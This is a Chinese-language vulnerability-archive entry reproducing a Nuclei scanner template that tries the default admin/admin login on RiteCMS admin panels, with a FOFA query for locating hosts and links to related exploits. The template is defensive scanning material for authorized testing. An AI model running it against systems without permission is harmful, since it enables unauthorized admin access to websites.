---
title: 'ritecms-default-login: RiteCMS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ritecms
product: RiteCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ritecms/ritecms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/uo8xQJM4kIzD_bCRX8SyEc-P8Gxm6cgfXtwW7l_7oPv7vjKOlT6v5UO7EiOCnha_M8UXXQRmMzipt7o3N9M
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ritecms/ritecms-default-login.yaml
- https://s4e.io/tools/ritecms-default-login-scanner
- https://github.com/handylulu/RiteCMS
- https://www.exploit-db.com/exploits/48636
- https://www.nmmapper.com/st/exploitdetails/48675/42933/ritecms-221-remote-code-execution/
---

# ritecms-default-login: RiteCMS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uo8xQJM4kIzD_bCRX8SyEc-P8Gxm6cgfXtwW7l_7oPv7vjKOlT6v5UO7EiOCnha_M8UXXQRmMzipt7o3N9M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RiteCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

RiteCMS Default Credentials were discovered.

## PoC

```yaml
id: ritecms-default-login

info:
  name: RiteCMS - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    RiteCMS Default Credentials were discovered.
  reference:
    - https://ritecms.com/
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="ritecms"
  tags: ritecms,default-login,vuln

variables:
  username: "admin"
  password: "admin"

http:
  - raw:
      - |
        POST {{path}}admin.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&userpw={{password}}

    payloads:
      path:
        - "/"
        - "/ritecms/"

    matchers:
      - type: dsl
        dsl:
          - "status_code == 302"
          - "contains_all(set_cookie, 'PHPSESSID','admin=true')"
        condition: and
# digest: 4a0a0047304502206eb1c72501be77ac3b2fbaa87b5a2e412ff271410000d1ec93cdd543daf6d59f022100f41d8eea2dfdf862624d13480cc3421fd643e50269fc652f166d3285ee19dc33:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ritecms-default-login-ritecms-default-login.yaml`](../../pocs/2025/2025_ritecms-default-login-ritecms-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ritecms/ritecms-default-login.yaml
- https://s4e.io/tools/ritecms-default-login-scanner
- https://github.com/handylulu/RiteCMS
- https://www.exploit-db.com/exploits/48636
- https://www.nmmapper.com/st/exploitdetails/48675/42933/ritecms-221-remote-code-execution/
